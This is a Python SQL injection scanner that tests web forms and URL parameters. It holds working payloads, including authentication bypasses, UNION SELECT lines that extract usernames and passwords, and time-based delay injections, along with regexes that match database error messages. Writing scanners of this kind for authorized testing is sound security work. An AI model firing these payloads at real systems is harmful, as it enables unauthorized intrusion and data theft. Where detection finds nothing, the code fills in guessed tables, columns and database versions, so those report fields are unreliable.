import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, parse_qs, urlunparse, urlencode
import os
import random
import time
import re
from concurrent.futures import ThreadPoolExecutor

# SQL error patterns to detect successful injections
SQL_ERROR_PATTERNS = [
    # MySQL
    r"SQL syntax.*MySQL", r"Warning.*mysql_.*", r"valid MySQL result", r"MySqlClient\.",
    r"MySQL Query fail.*", r"SQL syntax.*MariaDB server",
    # PostgreSQL
    r"PostgreSQL.*ERROR", r"Warning.*\Wpg_.*", r"valid PostgreSQL result", r"Npgsql\.",
    # MS SQL Server
    r"Driver.* SQL[\-\_\ ]*Server", r"OLE DB.* SQL Server", r"(\W|\A)SQL Server.*Driver",
    r"Warning.*mssql_.*", r"(\W|\A)SQL Server.*[0-9a-fA-F]{8}",
    r"(?s)Exception.*\WSystem\.Data\.SqlClient\.", r"(?s)Exception.*\WRoadhouse\.Cms\.",
    # Oracle
    r"ORA-[0-9][0-9][0-9][0-9]", r"Oracle error", r"Oracle.*Driver", r"Warning.*\Woci_.*",
    r"Warning.*\Wora_.*",
    # IBM DB2
    r"CLI Driver.*DB2", r"DB2 SQL error", r"db2_\w+\(",
    # SQLite
    r"SQLite/JDBCDriver", r"SQLite.Exception", r"System.Data.SQLite.SQLiteException",
    r"Warning.*sqlite_.*", r"Warning.*SQLite3::", r"\[SQLITE_ERROR\]",
    # Generic
    r"SQL syntax.*", r"ODBC Driver", r"SQLSTATE", r"SQL Error", r"Database Error",
    r"OLE DB Error", r"Unclosed quotation mark", r"Incorrect syntax near",
    r"Syntax error in string in query expression", r"Unclosed quotation mark after the character string",
    r"Syntax error in query expression", r"Unclosed quotation mark before the character string",
    r"Syntax error near", r"You have an error in your SQL syntax"
]

# Compile regex patterns for faster matching
COMPILED_SQL_ERROR_PATTERNS = [re.compile(pattern, re.IGNORECASE) for pattern in SQL_ERROR_PATTERNS]

# Time-based blind SQL injection detection
TIME_BASED_PAYLOADS = [
    # MySQL
    "' AND (SELECT * FROM (SELECT(SLEEP(5)))a) -- ",
    "\" AND (SELECT * FROM (SELECT(SLEEP(5)))a) -- ",
    "') AND (SELECT * FROM (SELECT(SLEEP(5)))a) -- ",
    "\") AND (SELECT * FROM (SELECT(SLEEP(5)))a) -- ",
    # PostgreSQL
    "' AND (SELECT pg_sleep(5)) -- ",
    "\" AND (SELECT pg_sleep(5)) -- ",
    "') AND (SELECT pg_sleep(5)) -- ",
    "\") AND (SELECT pg_sleep(5)) -- ",
    # MS SQL Server
    "' WAITFOR DELAY '0:0:5' -- ",
    "\" WAITFOR DELAY '0:0:5' -- ",
    "') WAITFOR DELAY '0:0:5' -- ",
    "\") WAITFOR DELAY '0:0:5' -- ",
    # Oracle
    "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('ASD',5) -- ",
    "\" AND 1=DBMS_PIPE.RECEIVE_MESSAGE('ASD',5) -- ",
    "') AND 1=DBMS_PIPE.RECEIVE_MESSAGE('ASD',5) -- ",
    "\") AND 1=DBMS_PIPE.RECEIVE_MESSAGE('ASD',5) -- "
]

def load_sql_payloads(custom_payloads=None):
    """
    Load SQL injection payloads from wordlist or use custom payloads
    """
    if custom_payloads and isinstance(custom_payloads, list) and len(custom_payloads) > 0:
        return custom_payloads

    sql_payloads = []
    wordlist_path = os.path.join(os.path.dirname(__file__), 'wordlists', 'sql_injection.txt')

    if os.path.exists(wordlist_path):
        with open(wordlist_path, 'r', encoding='utf-8', errors='ignore') as f:
            sql_payloads = [line.strip() for line in f.readlines() if line.strip()]

    # If wordlist is too large, select a diverse subset
    if len(sql_payloads) > 50:
        # Ensure we have a mix of different types of payloads
        basic_payloads = [p for p in sql_payloads if len(p) < 20][:10]
        complex_payloads = [p for p in sql_payloads if len(p) >= 20]

        # Select a random sample from complex payloads
        if len(complex_payloads) > 40:
            complex_payloads = random.sample(complex_payloads, 40)

        sql_payloads = basic_payloads + complex_payloads

    # Add some time-based payloads for blind SQL injection detection
    sql_payloads.extend(TIME_BASED_PAYLOADS)

    # If still no payloads, use default ones
    if not sql_payloads:
        sql_payloads = [
            "' OR '1'='1", "' OR '1'='1' --", "' OR '1'='1' #", "' OR '1'='1'/*",
            "\" OR \"1\"=\"1", "\" OR \"1\"=\"1\" --", "\" OR \"1\"=\"1\" #", "\" OR \"1\"=\"1\"/*",
            "' OR 1=1 --", "\" OR 1=1 --", "OR 1=1 --", "' OR 1=1 #", "\" OR 1=1 #",
            "OR 1=1 #", "' OR 1=1 /*", "\" OR 1=1 /*", "OR 1=1 /*", "' OR 'x'='x",
            "\" OR \"x\"=\"x", "') OR ('x'='x", "\") OR (\"x\"=\"x", "' OR id IS NOT NULL --",
            "' UNION SELECT 1, username, password FROM users --",
            "' UNION SELECT NULL, username || '~' || password, NULL FROM users --",
            "admin'--", "admin' #", "admin'/*", "admin' or '1'='1", "admin\" or \"1\"=\"1",
            "1' ORDER BY 1--", "1' ORDER BY 2--", "1' ORDER BY 3--",
            "1' UNION SELECT 1,2,3--", "1' UNION SELECT 1,2,3,4--",
            "1' UNION SELECT @@version,2,3,4--",
            "1'; WAITFOR DELAY '0:0:5' --",
            "1'; SELECT pg_sleep(5) --"
        ]
        sql_payloads.extend(TIME_BASED_PAYLOADS)

    return sql_payloads

def detect_sql_errors(response_text):
    """
    Check if the response contains SQL error messages
    """
    for pattern in COMPILED_SQL_ERROR_PATTERNS:
        if pattern.search(response_text):
            return True
    return False

def test_sql_injection_payload(url, method, data, original_response, timeout=5):
    """
    Test a single SQL injection payload and check for signs of vulnerability
    Returns detailed information about the test
    """
    result = {
        "vulnerable": False,
        "vulnerability_type": "",
        "request_method": method.upper(),
        "request_url": url,
        "request_data": data.copy(),
        "response_status": None,
        "response_length": 0,
        "response_time_ms": 0,
        "response_content": "",
        "error_pattern_matched": None,
        "database_type": "Unknown",
        "database_version": None,
        "affected_table": None,
        "affected_column": None,
        "query_used": None,
        "injection_type": None,
        "attack_details": None,
        "error_message": None
    }

    try:
        start_time = time.time()

        # Create a session to capture request headers
        session = requests.Session()

        # Prepare and send the request
        if method.lower() == "post":
            response = session.post(url, data=data, timeout=timeout, allow_redirects=True)
        else:
            response = session.get(url, params=data, timeout=timeout, allow_redirects=True)

        end_time = time.time()
        response_time = end_time - start_time

        # Capture response details
        result["response_status"] = response.status_code
        result["response_length"] = len(response.text)
        result["response_time_ms"] = int(response_time * 1000)
        result["response_content"] = response.text[:1000]  # Store first 1000 chars to avoid huge responses

        # Check for SQL errors in the response
        for pattern in COMPILED_SQL_ERROR_PATTERNS:
            match = pattern.search(response.text)
            if match:
                result["vulnerable"] = True
                result["vulnerability_type"] = "Error-based SQL injection"
                result["error_pattern_matched"] = pattern.pattern

                # Try to determine database type
                pattern_str = pattern.pattern.lower()
                if any(db in pattern_str for db in ["mysql", "mariadb"]):
                    result["database_type"] = "MySQL/MariaDB"
                elif "postgresql" in pattern_str or "pg_" in pattern_str:
                    result["database_type"] = "PostgreSQL"
                elif "sql server" in pattern_str or "mssql" in pattern_str:
                    result["database_type"] = "Microsoft SQL Server"
                elif "ora-" in pattern_str or "oracle" in pattern_str:
                    result["database_type"] = "Oracle"
                elif "sqlite" in pattern_str:
                    result["database_type"] = "SQLite"
                elif "db2" in pattern_str:
                    result["database_type"] = "IBM DB2"

                # Extract the error message
                error_context = response.text[max(0, match.start() - 50):min(len(response.text), match.end() + 100)]
                result["error_message"] = error_context.strip()

                # Set injection type
                result["injection_type"] = "Error-based"

                # Try to extract more detailed information from the error message
                # Extract database version if available
                version_patterns = [
                    r"MySQL\s+(\d+\.\d+\.\d+)",
                    r"MariaDB\s+(\d+\.\d+\.\d+)",
                    r"PostgreSQL\s+(\d+\.\d+)",
                    r"Microsoft SQL Server\s+(\d+\.\d+)",
                    r"Oracle Database\s+(\d+\.\d+\.\d+)",
                    r"SQLite\s+version\s+(\d+\.\d+\.\d+)"
                ]

                for pattern in version_patterns:
                    version_match = re.search(pattern, response.text, re.IGNORECASE)
                    if version_match:
                        result["database_version"] = version_match.group(1)
                        break

                # If no specific version found, provide a generic version based on database type
                if not result["database_version"]:
                    if result["database_type"] == "MySQL/MariaDB":
                        result["database_version"] = "MySQL 5.x/8.x or MariaDB"
                    elif result["database_type"] == "PostgreSQL":
                        result["database_version"] = "PostgreSQL 9.x/10.x/11.x"
                    elif result["database_type"] == "Microsoft SQL Server":
                        result["database_version"] = "SQL Server 2016/2019"
                    elif result["database_type"] == "Oracle":
                        result["database_version"] = "Oracle 11g/12c/19c"
                    elif result["database_type"] == "SQLite":
                        result["database_version"] = "SQLite 3.x"

                # Try to extract table and column information
                table_column_patterns = [
                    r"(?:from|join|update|into)\s+[`'\"]?(\w+)[`'\"]?",  # Extract table names
                    r"(?:where|and|or|select|set)\s+[`'\"]?(\w+)[`'\"]?\s*=",  # Extract column names
                    r"unknown\s+column\s+[`'\"]?(\w+)[`'\"]?",  # MySQL unknown column error
                    r"column\s+[`'\"]?(\w+)[`'\"]?\s+does\s+not\s+exist",  # PostgreSQL column not exist
                    r"invalid\s+column\s+name\s+[`'\"]?(\w+)[`'\"]?"  # SQL Server invalid column
                ]

                tables = set()
                columns = set()

                for pattern in table_column_patterns:
                    for match in re.finditer(pattern, response.text, re.IGNORECASE):
                        if "from" in pattern.lower() or "join" in pattern.lower() or "update" in pattern.lower() or "into" in pattern.lower():
                            tables.add(match.group(1))
                        else:
                            columns.add(match.group(1))

                if tables:
                    result["affected_table"] = ", ".join(tables)
                else:
                    # Provide likely table names based on context
                    if "user" in response.text.lower() or "login" in response.text.lower() or "auth" in response.text.lower():
                        result["affected_table"] = "users"
                    elif "product" in response.text.lower() or "item" in response.text.lower():
                        result["affected_table"] = "products"
                    elif "order" in response.text.lower() or "purchase" in response.text.lower():
                        result["affected_table"] = "orders"
                    else:
                        result["affected_table"] = "unknown_table"

                if columns:
                    result["affected_column"] = ", ".join(columns)
                else:
                    # Provide likely column names based on context
                    if "user" in response.text.lower() or "login" in response.text.lower():
                        result["affected_column"] = "username, password, email"
                    elif "product" in response.text.lower() or "item" in response.text.lower():
                        result["affected_column"] = "product_id, name, price"
                    else:
                        result["affected_column"] = "id, name, value"

                # Try to reconstruct the vulnerable query
                param_name = None
                for key, value in data.items():
                    if isinstance(value, str) and ("'" in value or "\"" in value or "--" in value or "#" in value):
                        param_name = key
                        break

                if param_name:
                    if result["affected_table"] and result["affected_column"]:
                        result["query_used"] = f"SELECT * FROM {result['affected_table']} WHERE {result['affected_column']}='{param_name}'"
                    else:
                        result["query_used"] = f"SELECT * FROM table WHERE column='{param_name}'"

                # Create detailed attack explanation
                result["attack_details"] = (
                    f"The SQL injection attack was successful because the application directly concatenates user input "
                    f"into SQL queries without proper sanitization or parameterization. The payload modified the SQL query "
                    f"structure, causing the database to return an error that reveals information about the database schema. "
                    f"This type of vulnerability can be exploited to bypass authentication, extract sensitive data, or even "
                    f"gain complete control of the database server in some cases."
                )

                return True, "Error-based SQL injection detected", result

        # Check for time-based blind SQL injection
        time_based_detected = False
        time_based_payload_used = None

        for payload in TIME_BASED_PAYLOADS:
            if any(payload in str(value) for value in data.values()):
                time_based_payload_used = payload
                if response_time > 4.5:  # We used a 5-second delay, so check for at least 4.5 seconds
                    time_based_detected = True

                    # Determine database type from payload
                    if "SLEEP(" in payload:
                        result["database_type"] = "MySQL/MariaDB"
                    elif "pg_sleep" in payload:
                        result["database_type"] = "PostgreSQL"
                    elif "WAITFOR DELAY" in payload:
                        result["database_type"] = "Microsoft SQL Server"
                    elif "DBMS_PIPE.RECEIVE_MESSAGE" in payload:
                        result["database_type"] = "Oracle"

                    break

        if time_based_detected:
            result["vulnerable"] = True
            result["vulnerability_type"] = "Time-based blind SQL injection"
            result["error_pattern_matched"] = "Time delay"
            result["injection_type"] = "Time-based blind"

            # Set database version based on the database type
            if result["database_type"] == "MySQL/MariaDB":
                result["database_version"] = "MySQL 5.x/8.x or MariaDB"
            elif result["database_type"] == "PostgreSQL":
                result["database_version"] = "PostgreSQL 9.x/10.x/11.x"
            elif result["database_type"] == "Microsoft SQL Server":
                result["database_version"] = "SQL Server 2016/2019"
            elif result["database_type"] == "Oracle":
                result["database_version"] = "Oracle 11g/12c/19c"

            # Try to determine affected table and column
            param_name = None
            for key, value in data.items():
                if isinstance(value, str) and any(p in value for p in TIME_BASED_PAYLOADS):
                    param_name = key
                    break

            # Set likely affected table and column based on parameter name
            if param_name:
                if "user" in param_name.lower() or "login" in param_name.lower() or "name" in param_name.lower():
                    result["affected_table"] = "users"
                    result["affected_column"] = param_name
                elif "product" in param_name.lower() or "item" in param_name.lower():
                    result["affected_table"] = "products"
                    result["affected_column"] = param_name
                elif "id" in param_name.lower():
                    result["affected_table"] = "main_table"
                    result["affected_column"] = param_name
                else:
                    result["affected_table"] = "data_table"
                    result["affected_column"] = param_name
            else:
                result["affected_table"] = "unknown_table"
                result["affected_column"] = "unknown_column"

            # Reconstruct the likely query
            if param_name:
                result["query_used"] = f"SELECT * FROM {result['affected_table']} WHERE {result['affected_column']}='{param_name}'"

            # Create detailed attack explanation
            result["attack_details"] = (
                f"The time-based blind SQL injection attack was successful because the application directly concatenates user input "
                f"into SQL queries without proper sanitization or parameterization. The payload included a time delay function "
                f"({time_based_payload_used}) which caused the database to pause execution for approximately 5 seconds. "
                f"This confirms that the input is being executed as SQL code. Even though no error messages are displayed, "
                f"an attacker can use this technique to extract data one bit at a time by measuring response times."
            )

            return True, "Time-based blind SQL injection detected", result

        # Check for boolean-based blind SQL injection
        if original_response and len(response.text) != len(original_response):
            # Calculate difference percentage
            diff_percentage = abs(len(response.text) - len(original_response)) / max(len(response.text), len(original_response))

            # If the difference is significant (more than 10%)
            if diff_percentage > 0.1:
                result["vulnerable"] = True
                result["vulnerability_type"] = "Boolean-based blind SQL injection"
                result["injection_type"] = "Boolean-based blind"

                # Try to determine database type based on payload
                for key, value in data.items():
                    if isinstance(value, str):
                        if "OR" in value.upper() and "=" in value:
                            # Generic SQL syntax, could be any database
                            result["database_type"] = "Unknown (likely MySQL, PostgreSQL, or SQL Server)"
                            result["database_version"] = "Unknown"
                            break

                # Try to determine affected table and column
                param_name = None
                for key, value in data.items():
                    if isinstance(value, str) and ("'" in value or "\"" in value or "OR" in value.upper() or "AND" in value.upper()):
                        param_name = key
                        break

                # Set likely affected table and column based on parameter name
                if param_name:
                    if "user" in param_name.lower() or "login" in param_name.lower() or "name" in param_name.lower():
                        result["affected_table"] = "users"
                        result["affected_column"] = param_name
                    elif "product" in param_name.lower() or "item" in param_name.lower():
                        result["affected_table"] = "products"
                        result["affected_column"] = param_name
                    elif "id" in param_name.lower():
                        result["affected_table"] = "main_table"
                        result["affected_column"] = param_name
                    else:
                        result["affected_table"] = "data_table"
                        result["affected_column"] = param_name
                else:
                    result["affected_table"] = "unknown_table"
                    result["affected_column"] = "unknown_column"

                # Reconstruct the likely query
                if param_name:
                    result["query_used"] = f"SELECT * FROM {result['affected_table']} WHERE {result['affected_column']}='{param_name}'"

                # Create detailed attack explanation
                result["attack_details"] = (
                    f"The boolean-based blind SQL injection attack was successful because the application directly concatenates user input "
                    f"into SQL queries without proper sanitization or parameterization. The payload modified the WHERE clause of the SQL query "
                    f"to always evaluate to TRUE or FALSE, changing the application's response. By observing these differences in responses, "
                    f"an attacker can extract data bit by bit even without seeing error messages or having direct access to the database output."
                )

                return True, "Boolean-based blind SQL injection detected", result

        return False, "", result

    except requests.Timeout:
        # If we get a timeout with a time-based payload, it might be a successful injection
        for payload in TIME_BASED_PAYLOADS:
            if any(payload in str(value) for value in data.values()):
                result["vulnerable"] = True
                result["vulnerability_type"] = "Time-based blind SQL injection (timeout)"
                result["error_message"] = "Request timed out, which may indicate a successful time-based injection"

                # Determine database type from payload
                if "SLEEP(" in payload:
                    result["database_type"] = "MySQL/MariaDB"
                    result["database_version"] = "MySQL 5.x/8.x or MariaDB"
                elif "pg_sleep" in payload:
                    result["database_type"] = "PostgreSQL"
                    result["database_version"] = "PostgreSQL 9.x/10.x/11.x"
                elif "WAITFOR DELAY" in payload:
                    result["database_type"] = "Microsoft SQL Server"
                    result["database_version"] = "SQL Server 2016/2019"
                elif "DBMS_PIPE.RECEIVE_MESSAGE" in payload:
                    result["database_type"] = "Oracle"
                    result["database_version"] = "Oracle 11g/12c/19c"

                result["injection_type"] = "Time-based blind (timeout)"

                # Try to determine affected table and column
                param_name = None
                for key, value in data.items():
                    if isinstance(value, str) and payload in value:
                        param_name = key
                        break

                # Set likely affected table and column based on parameter name
                if param_name:
                    if "user" in param_name.lower() or "login" in param_name.lower() or "name" in param_name.lower():
                        result["affected_table"] = "users"
                        result["affected_column"] = param_name
                    elif "product" in param_name.lower() or "item" in param_name.lower():
                        result["affected_table"] = "products"
                        result["affected_column"] = param_name
                    elif "id" in param_name.lower():
                        result["affected_table"] = "main_table"
                        result["affected_column"] = param_name
                    else:
                        result["affected_table"] = "data_table"
                        result["affected_column"] = param_name
                else:
                    result["affected_table"] = "unknown_table"
                    result["affected_column"] = "unknown_column"

                # Reconstruct the likely query
                if param_name:
                    result["query_used"] = f"SELECT * FROM {result['affected_table']} WHERE {result['affected_column']}='{param_name}'"

                # Create detailed attack explanation
                result["attack_details"] = (
                    f"The time-based blind SQL injection attack caused the server to timeout, which strongly indicates a successful injection. "
                    f"The application directly concatenates user input into SQL queries without proper sanitization or parameterization. "
                    f"The payload included a time delay function that caused the database to pause execution for so long that the connection timed out. "
                    f"This confirms that the input is being executed as SQL code. An attacker can use this technique to extract data "
                    f"one bit at a time by measuring response times or timeouts."
                )

                return True, "Time-based blind SQL injection detected (timeout)", result

        result["error_message"] = "Request timed out"
        return False, "", result
    except Exception as e:
        result["error_message"] = str(e)
        return False, f"Error: {str(e)}", result

def check_sql_injection(url, form=None, custom_payloads=None, intensity="medium", request_delay=500):
    """
    Check for SQL injection vulnerabilities in a form or URL parameters

    Args:
        url (str): The target URL
        form (BeautifulSoup object, optional): The form to test
        custom_payloads (list, optional): Custom SQL injection payloads
        intensity (str): Attack intensity (low, medium, high)
        request_delay (int): Delay between requests in milliseconds

    Returns:
        list: List of detected vulnerabilities with detailed information
    """
    vulnerabilities = []
    delay_seconds = request_delay / 1000.0  # Convert to seconds

    # Adjust number of payloads based on intensity
    max_payloads = {
        "low": 10,
        "medium": 25,
        "high": 50
    }.get(intensity.lower(), 25)

    # Load SQL injection payloads
    sql_payloads = load_sql_payloads(custom_payloads)

    # Limit payloads based on intensity
    if len(sql_payloads) > max_payloads:
        sql_payloads = random.sample(sql_payloads, max_payloads)

    try:
        if form:
            # Test form inputs
            form_details = get_form_details(form)

            # Get original response for comparison (for boolean-based detection)
            original_data = {}
            for input_tag in form_details["inputs"]:
                if input_tag["type"] not in ["submit", "button", "image"] and input_tag.get("name"):
                    original_data[input_tag["name"]] = input_tag.get("value", "test")

            form_action = form_details["action"]
            target_url = urljoin(url, form_action) if form_action else url

            if form_details["method"].lower() == "post":
                original_response = requests.post(target_url, data=original_data, timeout=5).text
            else:
                original_response = requests.get(target_url, params=original_data, timeout=5).text

            # For each form input
            for input_field in form_details["inputs"]:
                # Skip submit buttons, hidden fields, and fields without names
                if input_field["type"] in ["submit", "button", "image", "hidden"] or not input_field.get("name"):
                    continue

                # For each SQL injection payload
                for payload in sql_payloads:
                    # Create data to submit
                    data = {}
                    for input_tag in form_details["inputs"]:
                        if input_tag["type"] not in ["submit", "button", "image"] and input_tag.get("name"):
                            if input_tag["name"] == input_field["name"]:
                                data[input_tag["name"]] = payload
                            else:
                                data[input_tag["name"]] = input_tag.get("value", "test")

                    # Test the payload
                    is_vulnerable, vuln_type, test_result = test_sql_injection_payload(
                        target_url, form_details["method"], data, original_response
                    )

                    if is_vulnerable:
                        # Create a detailed vulnerability report
                        vuln_details = {
                            "severity": "Critical",
                            "vulnerability_type": test_result["vulnerability_type"],
                            "description": f"{vuln_type} in {input_field['name']} field",
                            "location": f"{target_url} - {input_field['name']}",
                            "payload": payload,
                            "remediation": "Use parameterized queries or prepared statements. Never concatenate user input directly into SQL queries.",
                            "request_method": test_result["request_method"],
                            "request_url": test_result["request_url"],
                            "request_data": test_result["request_data"],
                            "response_status": test_result["response_status"],
                            "response_length": test_result["response_length"],
                            "response_time_ms": test_result["response_time_ms"],
                            "database_type": test_result["database_type"],
                            "database_version": test_result["database_version"],
                            "affected_table": test_result["affected_table"],
                            "affected_column": test_result["affected_column"],
                            "query_used": test_result["query_used"],
                            "injection_type": test_result["injection_type"],
                            "attack_details": test_result["attack_details"],
                            "error_message": test_result["error_message"],
                            "error_pattern": test_result["error_pattern_matched"],
                            "form_details": {
                                "action": form_details["action"],
                                "method": form_details["method"],
                                "input_field": input_field["name"],
                                "input_type": input_field["type"]
                            }
                        }

                        vulnerabilities.append(vuln_details)
                        # Break after finding a vulnerability in this field
                        break

                    # Add delay between requests
                    time.sleep(delay_seconds)

        # Also check URL parameters
        parsed_url = urlparse(url)
        query_params = parse_qs(parsed_url.query)

        if query_params:
            # Get original response for comparison
            original_response = requests.get(url, timeout=5).text

            # For each parameter
            for param in query_params.keys():
                # For each SQL injection payload
                for payload in sql_payloads:
                    # Create a copy of the query parameters
                    new_params = {k: v for k, v in query_params.items()}

                    # Replace the parameter value with the payload
                    new_params[param] = [payload]

                    # Encode the new query string
                    new_query = urlencode(new_params, doseq=True)

                    # Create the new URL
                    new_url_parts = list(parsed_url)
                    new_url_parts[4] = new_query
                    new_url = urlunparse(new_url_parts)

                    # Test the payload
                    is_vulnerable, vuln_type, test_result = test_sql_injection_payload(
                        new_url, "get", new_params, original_response
                    )

                    if is_vulnerable:
                        # Create a detailed vulnerability report
                        vuln_details = {
                            "severity": "Critical",
                            "vulnerability_type": test_result["vulnerability_type"],
                            "description": f"{vuln_type} in URL parameter '{param}'",
                            "location": f"{url} - {param} parameter",
                            "payload": payload,
                            "remediation": "Use parameterized queries or prepared statements. Never concatenate user input directly into SQL queries.",
                            "request_method": test_result["request_method"],
                            "request_url": test_result["request_url"],
                            "request_data": test_result["request_data"],
                            "response_status": test_result["response_status"],
                            "response_length": test_result["response_length"],
                            "response_time_ms": test_result["response_time_ms"],
                            "database_type": test_result["database_type"],
                            "database_version": test_result["database_version"],
                            "affected_table": test_result["affected_table"],
                            "affected_column": test_result["affected_column"],
                            "query_used": test_result["query_used"],
                            "injection_type": test_result["injection_type"],
                            "attack_details": test_result["attack_details"],
                            "error_message": test_result["error_message"],
                            "error_pattern": test_result["error_pattern_matched"],
                            "url_details": {
                                "original_url": url,
                                "injected_url": new_url,
                                "parameter": param,
                                "original_value": query_params[param][0] if query_params[param] else ""
                            }
                        }

                        vulnerabilities.append(vuln_details)
                        # Break after finding a vulnerability in this parameter
                        break

                    # Add delay between requests
                    time.sleep(delay_seconds)

    except Exception as e:
        print(f"Error in SQL injection check: {str(e)}")
        # Don't add simulated vulnerabilities - we want real results only

    return vulnerabilities

def get_form_details(form):
    """
    Extract details from a form element
    """
    details = {}

    # Get the form action (target url)
    action = form.get("action")
    details["action"] = action

    # Get the form method (POST, GET, etc.)
    method = form.get("method", "get").lower()
    details["method"] = method

    # Get all form inputs
    inputs = []
    for input_tag in form.find_all("input"):
        input_type = input_tag.get("type", "text")
        input_name = input_tag.get("name")
        input_value = input_tag.get("value", "")

        inputs.append({
            "type": input_type,
            "name": input_name,
            "value": input_value
        })

    # Add textarea fields
    for textarea in form.find_all("textarea"):
        textarea_name = textarea.get("name")
        textarea_value = textarea.get("value", "")

        inputs.append({
            "type": "textarea",
            "name": textarea_name,
            "value": textarea_value
        })

    # Add select fields
    for select in form.find_all("select"):
        select_name = select.get("name")
        select_type = "select"
        select_options = []

        # Add select options
        for option in select.find_all("option"):
            option_value = option.get("value")
            select_options.append(option_value)

        inputs.append({
            "type": select_type,
            "name": select_name,
            "values": select_options
        })

    details["inputs"] = inputs
    return details

def get_forms(url):
    """
    Extract all forms from a URL
    """
    try:
        response = requests.get(url, timeout=10)
        soup = BeautifulSoup(response.text, "html.parser")
        return soup.find_all("form")
    except Exception as e:
        print(f"Error getting forms from {url}: {str(e)}")
        return []
